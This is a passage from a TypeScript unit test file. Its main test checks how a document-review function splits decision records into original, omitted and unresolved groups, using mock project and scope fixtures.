      expect(needCheckCardDetail(row, groups[0]!, true), token).toBe(reason);
      expect(formatNeedCheckCsv(groups, new Map(), true), token).toContain(reason);
    }
  });
});


it('partitions current decisions in input order while leaving changed, unknown and duplicate inputs unresolved', () => {
  const ids = ['original', 'omit', 'changed', 'explicitly-stale', 'undecided', 'duplicate', 'unknown'];
  const targets = ids.map(id => ({
    documentRefId: id, headTileDocumentId: 'tile-' + id, revisionAtAdd: 1, versionCount: 0, sourceJson: '{}',
  }));
  const scope: ProjectMethodScope = { projectCreatedAt: 1, versionJson: '{}', proofJson: '{}', targets };
  const project: LibraryProject = {
    id: 'project', name: 'Review inputs', createdAt: 1, updatedAt: 1,
    documents: ids.map(id => ({
      id, title: id, width: 8, height: 8, layerCount: 1, addedAt: 1, thumbnail: null, revisionAtAdd: 1,
      source: { kind: 'snapshot', tileDocumentId: id === 'changed' ? 'replacement' : 'tile-' + id },
    })),
  };
  const rows = ids.map((id, ordinal) => checkRow(ordinal, id, {
    state: id === 'explicitly-stale' ? 'stale' : 'needs-check',
    recordedHead: id === 'unknown' ? undefined : { headTileDocumentId: 'tile-' + id, revisionAtAdd: 1, versionCount: 0 },
  }));
  const duplicate = checkRow(6, 'duplicate', { recordedHead: rows[5]?.recordedHead });
  const stored = new Map<string, GroupDecisionRecord>(rows.filter(row => row.recordedHead && row.documentRefId !== 'undecided')
    .map(row => [groupDecisionRowKey(row), { ordinal: row.ordinal, documentRefId: row.documentRefId,
      kind: row.ordinal === 1 ? 'omit' : 'original', recordedHead: row.recordedHead!, decidedAt: row.ordinal }]));
  const ordered = Object.freeze([rows[3]!, ...rows.slice(0, 3), ...rows.slice(4), duplicate]);
  const split = splitNeedCheckDecisions(ordered, { ok: true, records: stored }, { project, scope, terminal: true });
  expect(split.original.map(({ row }) => row.documentRefId)).toEqual(['original']);
  expect(split.omit.map(({ row }) => row.documentRefId)).toEqual(['omit']);
  expect(split.unresolved.map(row => row.documentRefId)).toEqual(['explicitly-stale', 'changed', 'undecided', 'duplicate', 'unknown', 'duplicate']);
  expect(split.notCurrentCount).toBe(5);
  expect(splitNeedCheckDecisions(ordered, { ok: false }, { project, scope, terminal: true }).unresolved).toEqual(ordered);
});
